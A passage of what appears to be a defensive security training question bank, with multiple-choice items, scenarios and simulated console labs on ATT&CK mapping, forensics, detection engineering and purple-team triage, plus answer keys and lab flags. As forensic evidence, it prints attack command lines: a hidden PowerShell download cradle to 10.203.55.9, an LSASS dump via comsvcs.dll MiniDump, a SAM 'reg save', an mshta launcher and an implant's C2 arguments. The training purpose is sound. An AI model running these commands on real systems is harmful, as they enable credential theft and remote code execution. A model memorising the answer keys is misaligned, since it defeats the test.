    // ---- Q52 mshta proxy execution ----
    {
      idx: 52,
      type: "mcq",
      domain: "MITRE ATT&CK Mapping",
      points: 10,
      prompt:
        "Telemetry from a compromised workstation:\n\n" +
        "    mshta.exe vbscript:Execute(\"CreateObject(\"\"WScript.Shell\"\").Run \"\"powershell -enc ...\"\"\")\n" +
        "    (launched from a .hta file in the user's Downloads folder)\n\n" +
        "Which sub-technique covers mshta being used as the proxy interpreter?",
      options: [
        "T1218.005 — Signed Binary Proxy Execution: Mshta",
        "T1059.007 — Command and Scripting Interpreter: JavaScript/JScript",
        "T1218.011 — Signed Binary Proxy Execution: Rundll32",
        "T1204.002 — User Execution: Malicious File",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "mshta.exe — a signed Microsoft binary that natively executes script content — is the textbook signed-binary proxy: T1218.005. T1204.002 describes the user action (opening the .hta) earlier in the chain, the embedded vbscript is a scripting-interpreter step, and rundll32 (T1218.011) is a sibling proxy binary for a different invocation style. Detection for this family of chains keys on the proxy binary executing script-syntax arguments (vbscript:, javascript:) from user-writable paths.",
      },
    },
    // ---- Q53 arg_min ----
    {
      idx: 53,
      type: "mcq",
      domain: "Sigma & KQL Hunting",
      points: 10,
      prompt:
        "For a 'first time each device ran a given binary' baseline you need the EARLIEST record per DeviceId+FileName combination. Which KQL pattern does that?",
      options: [
        "DeviceProcessEvents | top 1 by Timestamp asc — returns a single global row.",
        "DeviceProcessEvents | summarize arg_min(Timestamp, ReportId) by DeviceId, FileName — arg_min keeps the row with the minimal Timestamp (with its ReportId) for each group; arg_max is the mirror image for the latest.",
        "DeviceProcessEvents | take_any(Timestamp) by DeviceId, FileName — take_any returns an arbitrary row, not the earliest.",
        "DeviceProcessEvents | sort by Timestamp asc | distinct DeviceId, FileName — distinct keeps the first occurrence per group only after a full sort, and drops the record fields you need.",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "arg_min/arg_max are the per-group extremes: summarize arg_min(Timestamp, ReportId) by DeviceId, FileName returns one row per device-binary pair with the earliest timestamp and the record id that goes with it — the standard first-seen baseline builder. top/take_any don't group meaningfully here, and the sort+distinct pattern works only for pure key deduplication while losing the payload columns you want to keep.",
      },
    },
    // ---- Q54 precision computation ----
    {
      idx: 54,
      type: "mcq",
      domain: "Detection Engineering",
      points: 10,
      prompt:
        "Last quarter your encoded-PowerShell rule fired 400 times; 12 of those were true positives. What is the rule's precision, and what is the operational consequence?",
      options: [
        "30% — true positives divided by false positives; the rule is acceptable.",
        "12% — you divide the true-positive count by 100 to get percent.",
        "3% — 12 true positives out of 400 alerts; at that precision analysts pre-dismiss the alert, so the rule's recall is irrelevant in practice no matter how high it is.",
        "97% — accuracy is one minus the error rate, and only 12 alerts were wrong.",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "Precision = TP / all alerts fired = 12/400 = 3%. The consequence is human: analysts triage by history, and a 3%-precision queue trains them to dismiss — meaning even a genuine catch in that queue dies unread. Fix precision through parent/publisher-based exclusions and enrichment before celebrating recall, and measure both before and after every tuning change.",
      },
    },
    // ---- Q55 PRACTICAL purple DC log via sudo ----
    {
      idx: 55,
      type: "practical",
      domain: "Purple Team Operations",
      points: 30,
      prompt: "IN-CONSOLE LAB — post-exercise triage of a domain controller's root-only Security export.",
      brief:
        "Purple exercise EX-88 ran three credential-access atomics against DC01 this morning. You are on the SOC triage box; the DC's raw Security export was copied here but is root-only. Tier-2 analysts have sudo on triage boxes. Per the exercise ground rules, step tokens appear in the command lines of successful steps only.",
      task:
        "Read the runbook and the raw DC export, work out which atomic actually produced dumped credentials (a dump-file write followed), and submit the exercise token embedded in that command line.",
      format: "rtd{snake_case_words}",
      practical: {
        brief:
          "Purple exercise EX-88 ran three credential-access atomics against DC01 this morning. You are on the SOC triage box; the DC's raw Security export was copied here but is root-only. Tier-2 analysts have sudo on triage boxes. Per the exercise ground rules, step tokens appear in the command lines of successful steps only.",
        task:
          "Read the runbook and the raw DC export, work out which atomic actually produced dumped credentials (a dump-file write followed), and submit the exercise token embedded in that command line.",
        format: "rtd{snake_case_words}",
        env: {
          host: "triage-pc",
          user: "blue",
          os: "Ubuntu 22.04 (SOC triage)",
          motd: "triage-pc — EX-88 post-run triage (simulated)",
          files: {
            "/home/blue/README.txt":
              "EX-88 (purple exercise) — post-run triage\n" +
              "==========================================\n" +
              "The red cell ran THREE credential-access atomics against DC01 this\n" +
              "morning (see runbook-EX88.md). Determine which atomic actually\n" +
              "produced dumped credentials — evidence: a dump file WRITE, not just\n" +
              "a process launch — and submit the exercise token embedded in that\n" +
              "atomic's command line.\n" +
              "\n" +
              "The raw DC export is root-only at:\n" +
              "    /var/secure/dc01-security.evtx.txt\n" +
              "Tier-2 has sudo on this box — `sudo cat` works on /var/secure.",
            "/home/blue/runbook-EX88.md":
              "# EX-88 planned atomics (credential access, T1003 family)\n" +
              "A1  T1003.001  LSASS read from a standalone binary (p1088.exe)\n" +
              "A2  T1003.001  comsvcs.dll MiniDump via rundll32 — the inline export\n" +
              "               file name carries the exercise token\n" +
              "A3  T1003.002  offline SAM harvest via `reg save`\n" +
              "Ground rules: EDR in audit mode for A2; tokens are embedded in the\n" +
              "command line of SUCCESSFUL steps only (a killed or denied step\n" +
              "carries no token).",
            "/home/blue/notes/sudo-policy.txt":
              "Tier-2 analysts: full sudo on triage workstations.\n" +
              "Raw DC exports under /var/secure are 0640 root:root — always read\n" +
              "them with `sudo cat <path>`.",
            "/home/blue/ex88-scope.md":
              "Exercise window: 07:55–08:10Z, 2025-03-11.\n" +
              "Targets: DC01 only. Red cell identity: CORP\\\\redcell.\n" +
              "All exercise artifacts tagged EX-88 for later correlation.",
            "/home/blue/detection-inventory.md":
              "Active detections at exercise time:\n" +
              "  SIG-LSASS-07   rundll32 + comsvcs MiniDump pattern (Sigma, 4688)\n" +
              "  EDR-BLOCK-01   LSASS handle from unsigned binaries (prevention)\n" +
              "Note: EDR-BLOCK-01 applies to standalone binaries (A1-style),\n" +
              "but rundll32.exe is a signed OS binary — A2 runs under its cover.",
            "/home/blue/.bash_history":
              "cat runbook-EX88.md\n" +
              "sudo cat /var/secure/dc01-security.evtx.txt\n" +
              "grep -i minidump /var/secure/dc01-security.evtx.txt",
          },
          commands: {
            "sudo cat /var/secure/dc01-security.evtx.txt":
              "2025-03-11 07:58:12  4776  NTLM credential validation  svc_backup  WKS-2210\n" +
              "2025-03-11 07:59:01  4688  process create  Image: C:\\Tools\\ex88\\p1088.exe\n" +
              "      Cmd: p1088.exe sekurlsa::logonpasswords   Caller: CORP\\redcell\n" +
              "2025-03-11 07:59:02  4689  process exit  p1088.exe  (0xC0000409 — killed by EDR policy)\n" +
              "2025-03-11 08:01:17  4688  process create  Image: C:\\Windows\\System32\\rundll32.exe\n" +
              "      Cmd: rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 712 C:\\Windows\\Temp\\ex88_rtd{lsass_minidump_purple}.dmp full\n" +
              "      Caller: CORP\\redcell\n" +
              "2025-03-11 08:01:18  4663  object access  File: C:\\Windows\\Temp\\ex88_rtd{lsass_minidump_purple}.dmp\n" +
              "      Access: WriteData  by rundll32.exe\n" +
              "2025-03-11 08:03:44  4688  process create  Image: C:\\Windows\\System32\\reg.exe\n" +
              "      Cmd: reg.exe save HKLM\\SAM C:\\Windows\\Temp\\sam.hive   Caller: CORP\\redcell\n" +
              "2025-03-11 08:03:45  4689  process exit  reg.exe (0x1 — access denied writing hive, non-SYSTEM caller)\n" +
              "2025-03-11 08:04:02  4776  NTLM credential validation  svc_backup  WKS-2210\n" +
              "2025-03-11 08:06:11  4688  process create  Image: C:\\Windows\\System32\\taskhostw.exe (scheduled task maintenance, unrelated)",
          },
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{lsass_minidump_purple}"],
        explain:
          "A1 launched but was killed by EDR policy (exit 0xC0000409, no dump artifact); A3 launched but reg save was denied (exit 0x1 — the caller was not SYSTEM); A2's rundll32 + comsvcs.dll MiniDump line is followed four hundred milliseconds later by a 4663 WriteData on the .dmp file — the dump landed, and that command line embeds the exercise token. Correlating 4688 (launch), 4689 (exit codes) and 4663 (file write) is exactly how execution success is adjudicated from a DC Security log.",
      },
    },
    // ---- Q56 evidence hashing ----
    {
      idx: 56,
      type: "mcq",
      domain: "Digital Forensics",
      points: 10,
      prompt:
        "Disk image acquired from a compromised server. Which hashing practice is forensically sound?",
      options: [
        "Hash only the largest files inside the image — small files cannot affect integrity findings.",
        "Hash the source disk in place before acquisition and skip post-acquisition hashing to save time.",
        "Rely exclusively on the E01 container's internal CRC blocks; never compute an independent digest.",
        "Compute a digest of the acquired image, verify it against the hash the acquisition tool reported at capture time, and re-verify before analysis — for raw/dd images hash the image file itself, documenting tool, algorithm and timestamps.",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "Integrity is a chain: the acquisition tool computes a hash at capture, you verify the stored image matches it when you take custody, and you re-verify before analysis to catch silent bit-rot or tampering in between. E01 CRC blocks detect transfer corruption per-chunk but are not a substitute for the documented image-level digest, and a source-disk-only hash says nothing about the copy you will actually analyze.",
      },
    },
    // ---- Q57 hollowing indicators multi ----
    {
      idx: 57,
      type: "multi",
      domain: "Memory Forensics",
      points: 10,
      prompt:
        "You are writing a memory-analysis runbook for 'process hollowing' (T1055.004). Select every finding that SUPPORTS a hollowing conclusion (select all that apply).",
      options: [
        "The process's main-module VAD is MEM_PRIVATE with PAGE_EXECUTE_READWRITE — the original mapped image has been replaced by private memory.",
        "The process is absent from windows.psscan but present in windows.pslist.",
        "The in-memory PE of the main module no longer matches the on-disk file (headers, sections and hashes diverge).",
        "The PEB's loaded-module list still names the legitimate binary while the memory it points to contains different code — image identity and memory contents disagree.",
        "The main-module VAD protection is PAGE_READONLY with copy-on-write, identical to a freshly launched legitimate process.",
      ],
      answer: {
        type: "multi",
        idxs: [0, 2, 3],
        explain:
          "Hollowing's signature is the substitution: the private RWX main module, the on-disk/on-memory mismatch, and the PEB still advertising the legit binary name while its image contains something else. A psscan/pslist discrepancy indicates process hiding (unlinked EPROCESS), a different attack; and a normal copy-on-write RX mapping is exactly what an untampered process looks like.",
      },
    },
    // ---- Q58 import table capability ----
    {
      idx: 58,
      type: "mcq",
      domain: "Malware Analysis",
      points: 10,
      prompt:
        "After unpacking, a sample's import table resolves to:\n\n" +
        "    dbghelp.dll:   MiniDumpWriteDump\n" +
        "    KERNEL32.dll:  OpenProcess, ReadProcessMemory\n\n" +
        "Which capability does this minimal import set indicate?",
      options: [
        "Credential dumping: opening another process, reading its memory and writing a minidump — OpenProcess + ReadProcessMemory + MiniDumpWriteDump is the LSASS-dump (T1003.001) pattern regardless of the binary's name.",
        "Process injection — but CreateRemoteThread is missing, so no conclusion is possible.",
        "Keylogging — though GetAsyncKeyState is absent, imports can be resolved dynamically.",
        "Anti-analysis self-defense — IsDebuggerPresent is the expected import for that behavior.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Capability-based triage reads imports as verbs: open a process, read its memory, write a minidump file. That trio is the fingerprint of LSASS credential dumping via dbghelp — the same mechanism procdump-style tooling exposes legitimately. The distractors note correctly that APIs can be resolved dynamically, but when imports ARE present they are the cheapest ground truth about intent, and none of the named APIs belong to injection, keylogging or anti-debug behavior.",
      },
    },
    // ---- Q59 SCENARIO memory correlation ----
    {
      idx: 59,
      type: "scenario",
      domain: "Memory Forensics",
      points: 20,
      prompt:
        "HANDS-ON — correlate Volatility output into a defensible conclusion.",
      scenario: {
        brief:
          "Case NW-2210: a user reported 'updater' popups, EDR shows nothing, and a memory image was acquired. You have the three most relevant plugin outputs.",
        artifacts: [
          {
            name: "windows.pslist (excerpt)",
            body:
              "PID   PPID  Name            CreationTime\n" +
              "2168  1160  explorer.exe    2025-03-10 08:03:02\n" +
              "2184  2168  powershell.exe  2025-03-11 08:41:58\n" +
              "4012  2184  updchk.exe      2025-03-11 08:42:44",
          },
          {
            name: "windows.cmdline (excerpt)",
            body:
              "PID 2184: \"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\" -nop -w hidden -c IEX((New-Object Net.WebClient).DownloadString('http://10.203.55.9/s.js'))\n" +
              "PID 4012: \"C:\\Users\\Public\\updchk.exe\" --install --quiet",
          },
          {
            name: "windows.malfind (excerpt)",
            body:
              "PID 4012  updchk.exe  0x1a0000  PAGE_EXECUTE_READWRITE  PrivateMemory: True\n" +
              "  MZ header + PE section table present (dumped: 0x1a0000.dmp)\n" +
              "PID 2184  powershell.exe  0x23f00000  PAGE_EXECUTE_READWRITE  PrivateMemory: True\n" +
              "  MZ header + PE section table present",
          },
        ],
        task:
          "Which conclusion is best supported by ALL THREE outputs together?",
        format: "Pick one option.",
      },
      options: [
        "updchk.exe is a legitimate .NET application — RWX private pages are expected JIT-compiled output, no action needed.",
        "explorer.exe is the compromised process — it is the root parent of the chain.",
        "The MZ headers prove the on-disk binaries are packers, so the finding is a static-analysis issue only.",
        "updchk.exe is an attacker stager: spawned by a hidden PowerShell download cradle, running from a user-writable path with an unbacked RWX private PE region — consistent with an injected/hollowed payload executing from private memory.",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "Join the three views: pslist gives the chain (explorer → powershell at 08:41:58 → updchk.exe six seconds later), cmdline gives intent (-w hidden download cradle; the child installs quietly from C:\\Users\\Public), and malfind gives the payload evidence (private RWX regions with full PE headers in BOTH processes — JIT code never contains MZ/PE headers, killing the .NET explanation). explorer is just the shell parent; the malicious actors are the cradle and its child.",
      },
    },
    // ---- Q60 data-driven hunting ----
    {
      idx: 60,
      type: "mcq",
      domain: "Threat Hunting Methodology",
      points: 10,
      prompt:
        "There is no incident and no fresh threat report. Your team just gained DNS query telemetry it never had before. Which hunt mode fits this situation?",
      options: [
        "Intel-driven — park the new source until a vendor report supplies IOCs to search for.",
        "Data-driven: explore the new source for anomalies (rare query patterns, abnormally long subdomains, look-alike domains) with no pre-stated adversary hypothesis — the immediate goal is to learn what normal looks like and surface unknown-unknowns.",
        "Entity-driven — sweep every asset's compliance state and patch level.",
        "None — hunting requires at least one confirmed indicator to anchor it.",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "New telemetry is the classic data-driven trigger: you don't yet know what 'normal' looks like in that source, so the first hunts are baselining and anomaly work (frequency analysis, stacking, long-tail review). Intel-driven hunts come later, when reports give you specific behaviors to test against a source you now understand. Requiring an IOC anchor would waste the source's unique advantage — catching what no one has reported yet.",
      },
    },
    // ---- Q61 WMI subscription events ----
    {
      idx: 61,
      type: "mcq",
      domain: "MITRE ATT&CK Mapping",
      points: 10,
      prompt:
        "A Sysmon config review finds events 19, 20 and 21 (WmiEventFilter, WmiEventConsumer, WmiEventConsumerToFilter) appearing across the fleet. Which ATT&CK sub-technique do these evidence?",
      options: [
        "T1047 — Windows Management Instrumentation (remote execution)",
        "T1546.002 — Event Triggered Execution: Screensaver",
        "T1546.003 — Event Triggered Execution: Windows Management Instrumentation Event Subscription — the filter/consumer/binding triad IS a permanent WMI event subscription (19 = filter, 20 = consumer, 21 = the binding).",
        "T1003.003 — OS Credential Dumping: NTDS",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "WMI persistence is defined by three objects: a filter (the trigger condition, EID 19), a consumer (the action, EID 20 — often a command-line consumer), and the binding that marries them (EID 21). That maps to T1546.003 — event-triggered persistence that survives reboots and runs as SYSTEM. T1047 covers WMI as an execution vehicle (process call create); it's a different technique with different detections despite sharing the WMI plumbing.",
      },
    },
    // ---- Q62 SCENARIO timestomp verdict ----
    {
      idx: 62,
      type: "scenario",
      domain: "Digital Forensics",
      points: 20,
      prompt:
        "HANDS-ON — adjudicate the timestamps before they go into the report.",
      scenario: {
        brief:
          "During imaging of a logistics clerk's workstation you extracted this MFT record and its matching USN records. The case theory says the intruder staged tooling on 2025-03-11.",
        artifacts: [
          {
            name: "MFT record (file 8801)",
            body:
              "File: C:\\Users\\jdoe\\Documents\\!!staging.txt\n" +
              "$STANDARD_INFORMATION:\n" +
              "  Created:   2019-06-14 09:32:10\n" +
              "  Modified:  2019-06-14 09:32:10\n" +
              "  Accessed:  2019-06-14 09:32:10\n" +
              "  MFT Mod:  2019-06-14 09:32:10\n" +
              "$FILE_NAME (resident, parent 4781 = Documents):\n" +
              "  Created:   2025-03-11 09:58:02\n" +
              "  Modified:  2025-03-11 09:58:02\n" +
              "  MFT Mod:  2025-03-11 09:58:03",
          },
          {
            name: "USN journal records (same FRN 8801)",
            body:
              "2025-03-11 09:58:02  FILE_CREATE        !!staging.txt   (FRN 8801, PFRN 4781)\n" +
              "2025-03-11 09:58:09  DATA_EXTEND        !!staging.txt\n" +
              "2025-03-11 10:04:41  RENAME_OLD_NAME    !!staging.txt\n" +
              "2025-03-11 10:04:41  RENAME_NEW_NAME    notes_backup.txt",
          },
        ],
        task:
          "Which statement about the timestamps is correct?",
        format: "Pick one option.",
      },
      options: [
        "The $FILE_NAME timestamps were forged forward to 2025; $STANDARD_INFORMATION is the authoritative timeline.",
        "The $STANDARD_INFORMATION times were stomped back to 2019 — $FILE_NAME and the USN create record both independently anchor the file's true creation at 2025-03-11 09:58:02, which is the timeline the report must use.",
        "The file is a legitimately old document from 2019 that was merely re-opened; the USN records show a reinstall.",
        "The MFT record is corrupted — on a healthy NTFS volume $SI and $FN always agree.",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "Two kernel-side witnesses contradict the 2019 dates: $FILE_NAME (updated at create/rename time, not writable via user-mode file APIs) and the append-only USN journal, which logged the file's creation, data extension and rename on 2025-03-11. $SI is the one attribute classic timestomping tools rewrite, and its four identical 2019 values (down to the second) are the giveaway. Report the $FN/USN-anchored timeline: created 09:58:02, renamed at 10:04:41.",
      },
    },
    // ---- Q63 detection levels ----
    {
      idx: 63,
      type: "mcq",
      domain: "Detection Engineering",
      points: 10,
      prompt:
        "Using the four-level detection taxonomy — atomic (single event field), computed (value derived from one event), behavioral (sequence of events on one entity), correlational (judgment joining multiple sources/entities) — classify this rule:\n\n" +
        "    'Alert when a process whose parent is an Office app writes a Run key\n" +
        "     AND that same host beacons to a first-seen domain within 10 minutes.'",
      options: [
        "Atomic — a single field value is being checked.",
        "Computed — a derived value (first-seen) dominates the logic.",
        "Behavioral — a single-host sequence of events.",
        "Correlational — it joins process, registry and network telemetry across events and sources into one judgment that no single event can support, which is both its power (high signal) and its cost (pipeline complexity, more failure modes).",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "The rule fuses three telemetry streams (process creation with parent context, registry writes, network connections) and two derived concepts (first-seen domain, a time-bounded join) — a textbook correlational detection. Single-source steps in isolation would be either too noisy (every Run-key write) or too blind (every new domain); the correlation is where the precision comes from, at the price of depending on every upstream source being healthy.",
      },
    },
    // ---- Q64 emulation fidelity ----
    {
      idx: 64,
      type: "mcq",
      domain: "Adversary Emulation",
      points: 10,
      prompt:
        "You are emulating GREYHOUND's stager step, documented as: encoded PowerShell (-w hidden -enc, UTF-16LE base64) spawned by WINWORD.EXE with a payload of ~2KB. Which harness choice yields the highest-fidelity emulation?",
      options: [
        "Reproduce the exact observable invocation — same parent (WINWORD.EXE), same -w hidden -enc shape, a UTF-16LE base64 payload of comparable size — because detections respond to observables, not to technique IDs.",
        "Run any PowerShell script tagged T1059.001 — the ATT&CK ID is what coverage measures.",
        "Achieve effect-equivalence with a bash one-liner that downloads the same file — the effect is what matters.",
        "Skip execution and just mark T1059.001 as 'covered' in the matrix — execution is optional.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Fidelity lives in the observables: parent-child relationships, command-line shape, encoding, payload size and paths are exactly what your telemetry and rules consume. A PowerShell script launched from a console tests a different detection than an encoded cradle spawned by Word. The effect-equivalent one-liner tests nothing your rules will ever see, and marking coverage without execution is how matrices start lying.",
      },
    },
    // ---- Q65 PRACTICAL memory triage via ssh ----
    {
      idx: 65,
      type: "practical",
      domain: "Memory Forensics",
      points: 30,
      prompt: "IN-CONSOLE LAB — memory triage on the forensic collector.",
      brief:
        "Case NW-2210: a workstation memory image is held on the forensic collector, a separate host reachable over SSH, with Volatility 3 installed there. The image is registered under its case name, so the tools accept the short file name directly. You are on the IR workstation with the case notes.",
      task:
        "Profile the running processes in the image, identify the suspicious one, pull its command line, and submit the auth token it was started with.",
      format: "rtd{snake_case_words}",
      practical: {
        brief:
          "Case NW-2210: a workstation memory image is held on the forensic collector, a separate host reachable over SSH, with Volatility 3 installed there. The image is registered under its case name, so the tools accept the short file name directly. You are on the IR workstation with the case notes.",
        task:
          "Profile the running processes in the image, identify the suspicious one, pull its command line, and submit the auth token it was started with.",
        format: "rtd{snake_case_words}",
        env: {
          host: "ir-ws02",
          user: "analyst",
          os: "Ubuntu 22.04 (IR workstation)",
          motd: "ir-ws02 — incident response workstation (case NW-2210)",
          files: {
            "/home/analyst/README.txt":
              "CASE NW-2210 — WKS-2210 memory triage\n" +
              "=======================================\n" +
              "The physical memory image is on the forensic collector:\n" +
              "    ssh analyst@for-01\n" +
              "Volatility 3 is installed there. The image is registered under its\n" +
              "case name, so the exact invocation form is:\n" +
              "    vol -f win10-wks2210.raw windows.pslist\n" +
              "    vol -f win10-wks2210.raw windows.cmdline\n" +
              "    vol -f win10-wks2210.raw windows.malfind\n" +
              "Objective: identify the suspicious process, pull its command line,\n" +
              "and submit the auth token it was started with.",
            "/home/analyst/case-notes.txt":
              "WKS-2210: user reported 'updater' popups starting yesterday.\n" +
              "EDR console shows nothing (agent healthy, definitions current).\n" +
              "Memory acquired 2025-03-11 09:40Z. No disk image yet — memory first.\n" +
              "Known-benign on this host: OneDrive, Teams, the logistics portal app.",
            "/home/analyst/.bash_history":
              "ssh analyst@for-01\n" +
              "vol -f win10-wks2210.raw windows.pslist",
            "/home/analyst/evidence-chain.txt":
              "CASE NW-2210 — evidence chain\n" +
              "  2025-03-11 09:40Z  memory image acquired (win10-wks2210.raw, 8GB)\n" +
              "  2025-03-11 09:44Z  image registered on for-01 by case name\n" +
              "  2025-03-11 09:51Z  triage started — process listing first\n" +
              "Chain of custody requires every finding to carry a plugin + image name.",
            "/opt/tools/README.md":
              "# IR workstation tools\n" +
              "- memory triage happens on for-01 (vol registered there)\n" +
              "- disk artifacts: /opt/tools/kape wrappers (not for this case yet)\n" +
              "- report templates: /opt/tools/templates/ — copy the purple one",
          },
          systems: [
            {
              host: "for-01",
              user: "analyst",
              os: "Ubuntu 22.04 (forensic collector)",
              motd: "for-01 — forensic collector, Volatility 3 available (images registered by case name)",
              files: {
                "/home/analyst/images/README.txt":
                  "Images on this collector (registered by case name):\n" +
                  "  win10-wks2210.raw   — case NW-2210, Win10 19045, 8GB\n" +
                  "Run vol from anywhere — the case name resolves to the image.",
                "/home/analyst/notes.txt":
                  "Vol3 notes: symbol tables cached for Win10 19045 (PDB-based).\n" +
                  "Plugins used by this team: windows.pslist, windows.cmdline,\n" +
                  "windows.malfind. A bare `vol` prints the usage reminder.",
              },
              commands: {
                vol:
                  "usage: vol -f <image> <plugin>\n" +
                  "registered image: win10-wks2210.raw\n" +
                  "plugins on this collector: windows.pslist, windows.cmdline, windows.malfind",
                "vol -f win10-wks2210.raw windows.pslist":
                  "PID   PPID  Name             CreationTime\n" +
                  "4     0     System           2025-03-10 08:02:11\n" +
                  "216   4     smss.exe         2025-03-10 08:02:11\n" +
                  "348   216   csrss.exe        2025-03-10 08:02:13\n" +
                  "424   348   wininit.exe      2025-03-10 08:02:13\n" +
                  "508   348   winlogon.exe     2025-03-10 08:02:14\n" +
                  "596   508   services.exe     2025-03-10 08:02:15\n" +
                  "1160  596   svchost.exe      2025-03-10 08:02:16\n" +
                  "2168  1160  explorer.exe     2025-03-10 08:03:02\n" +
                  "2184  2168  powershell.exe   2025-03-11 08:41:58\n" +
                  "4012  2184  updchk.exe       2025-03-11 08:42:44",
                "vol -f win10-wks2210.raw windows.cmdline":
                  "PID   CommandLine\n" +
                  "2168  \"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\" -nop -w hidden -c IEX((New-Object Net.WebClient).DownloadString('http://10.203.55.9/s.js'))\n" +
                  "4012  \"C:\\Users\\Public\\updater.exe\" --install --c2 10.203.11.9:8443 --auth rtd{memdump_updater_beacon}",
                "vol -f win10-wks2210.raw windows.malfind":
                  "PID  Process         Address     Protection              PrivateMemory\n" +
                  "4012 updater.exe     0x1a0000    PAGE_EXECUTE_READWRITE   True   (MZ header present)\n" +
                  "2184 powershell.exe 0x23f00000  PAGE_EXECUTE_READWRITE   True   (MZ header present)",
              },
            },
          ],
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{memdump_updater_beacon}"],
        explain:
          "pslist shows an anomalous chain: explorer → powershell.exe at 08:41:58 → updater.exe seconds later, neither matching the known-benign set. cmdline exposes both: the hidden PowerShell download cradle, and updater.exe started with --c2 10.203.11.9:8443 and the --auth token. malfind corroborates with unbacked RWX PE regions in both processes. The classic memory triage order — list, correlate by PID, then pull command lines and injected regions — solves this in three plugin invocations.",
      },
    },
    // ---- Q66 vba close trigger ----
    {
      idx: 66,
      type: "mcq",
      domain: "Malware Analysis",
      points: 10,
      prompt:
        "A weaponized invoice workbook contains:\n\n" +
        "    Private Sub Document_Close()\n" +
        "        DropAndRun\n" +
        "    End Sub\n\n" +
        "Why does the operator use the close event instead of an open trigger?",
      options: [
        "AutoOpen no longer executes at all in modern Word versions.",
        "The payload fires when the victim closes the document after reading the invoice — delaying execution past the initial open, which defeats sandboxes that detonate only on open and evades analysts who macro-trace only Document_Open/AutoOpen.",
        "Document_Close runs with SYSTEM privileges, unlike open events.",
        "VBA cannot execute on open without a code-signing certificate.",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "Word exposes multiple auto-execution triggers: AutoOpen/Document_Open on open, AutoClose/Document_Close (and the legacy alias) on close. Gating the payload on close is pure sandbox evasion — detonation chambers typically open, wait, screenshot and discard, so the malicious action happens after the observation window. Detection answer: instrument script tracing on every auto-exec trigger, not just the open-side ones. AutoOpen remains fully functional in modern Word.",
      },
    },
    // ---- Q67 purple debrief multi ----
    {
      idx: 67,
      type: "multi",
      domain: "Purple Team Operations",
      points: 10,
      prompt:
        "You are assembling the debrief package for exercise EX-88. Select every item that belongs in a purple-team debrief (select all that apply).",
      options: [
        "A per-technique coverage matrix — detected / prevented / executed-no-signal — with the rule IDs that fired and the ones that should have.",
        "A telemetry gap register: which data sources were missing or silent per technique, with named owners for the enablement tickets.",
        "The red cell's exploit source code and C2 implant binaries, so blue can study them.",
        "Prioritized remediation tickets: rule changes, log-enablement tasks and re-test acceptance criteria.",
        "A list of exercise infrastructure IPs to permanently block at the perimeter.",
      ],
      answer: {
        type: "multi",
        idxs: [0, 1, 3],
        explain:
          "The debrief exists to convert exercise observations into engineering work: a coverage matrix that names rules, a gap register with owners, and remediation tickets with acceptance criteria (usually 'the same atomic test now fires rule X'). Implant source code is red-cell capability that blue doesn't need and creates a retention/liability problem, and the exercise IPs are synthetic infrastructure — blocking them forever is security theater that ignores the real finding.",
      },
    },
    // ---- Q68 navigator layer scores ----
    {
      idx: 68,
      type: "mcq",
      domain: "Adversary Emulation",
      points: 10,
      prompt:
        "An ATT&CK Navigator layer JSON in your emulation repo contains:\n\n" +
        "    \"techniques\": [ { \"techniqueID\": \"T1059.001\", \"score\": 4 }, ... ],\n" +
        "    \"gradient\": { \"colors\": [\"#f7fbff\", \"#08306b\"], \"minValue\": 0, \"maxValue\": 5 }\n\n" +
        "What does the per-technique score control?",
      options: [
        "Execution order — the harness runs techniques in descending score order.",
        "The repeat count — the harness executes each technique score-many times.",
        "A numeric value per technique that the gradient maps to color intensity on the matrix — a visualization/annotation channel that teams load with their own meaning (coverage level, priority, detection confidence), since the layer format itself executes nothing.",
        "The ATT&CK version of the technique the harness should emulate.",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "A Navigator layer is a visualization and annotation format: scores, colors, comments, metadata. The gradient simply translates score to shade. Teams commonly encode detection coverage (0 = invisible, 5 = full telemetry + rule) and render the heatmap in reviews. Execution behavior belongs to the emulation harness, which may READ the layer as input — but the layer itself is inert data, which is why keeping the layer synchronized with the actual plan is a review step, not an automation guarantee.",
      },
    },
    // ---- Q69 SCENARIO emulation plan audit ----
    {
      idx: 69,
      type: "scenario",
      domain: "Adversary Emulation",
      points: 20,
      prompt:
        "HANDS-ON — review the phasing of an emulation plan before it runs.",
      scenario: {
        brief:
          "EMU-77's plan is pasted below. One entry is mis-phased — assigned to a phase whose tactic does not match the technique's primary tactic. You must catch it before the harness burns lab time.",
        artifacts: [
          {
            name: "emu77 plan excerpt",
            body:
              "Phase 1 — Initial Access\n" +
              "  1.1  T1566.001  deliver invoice.xlsm via controlled phishing to 2 test mailboxes\n" +
              "  1.2  T1204.002  operator simulates the user click at 10:05 (documented click-through)\n" +
              "\n" +
              "Phase 2 — Execution & Persistence\n" +
              "  2.1  T1059.001  PowerShell stager (-enc, UTF-16LE, size-matched to intel)\n" +
              "  2.2  T1053.005  scheduled task 'OneDriveSyncUpdate' for persistence\n" +
              "  2.3  T1218.011  rundll32 proxy execution of an unsigned DLL\n" +
              "\n" +
              "Phase 3 — Credential Access\n" +
              "  3.1  T1003.001  comsvcs MiniDump against the canary LSASS workload",
          },
        ],
        task:
          "Which entry is mis-phased relative to its technique's primary ATT&CK tactic?",
        format: "Pick one option.",
      },
      options: [
        "2.3 — T1218.011 (Signed Binary Proxy Execution: Rundll32) is an Execution/Defense Evasion technique, not a persistence mechanism; the persistence role is already covered by 2.2.",
        "1.1 — spearphishing attachments are never mapped to Initial Access.",
        "2.2 — scheduled tasks are a Defense Evasion technique and cannot provide persistence.",
        "3.1 — credential dumping belongs in Initial Access.",
      ],
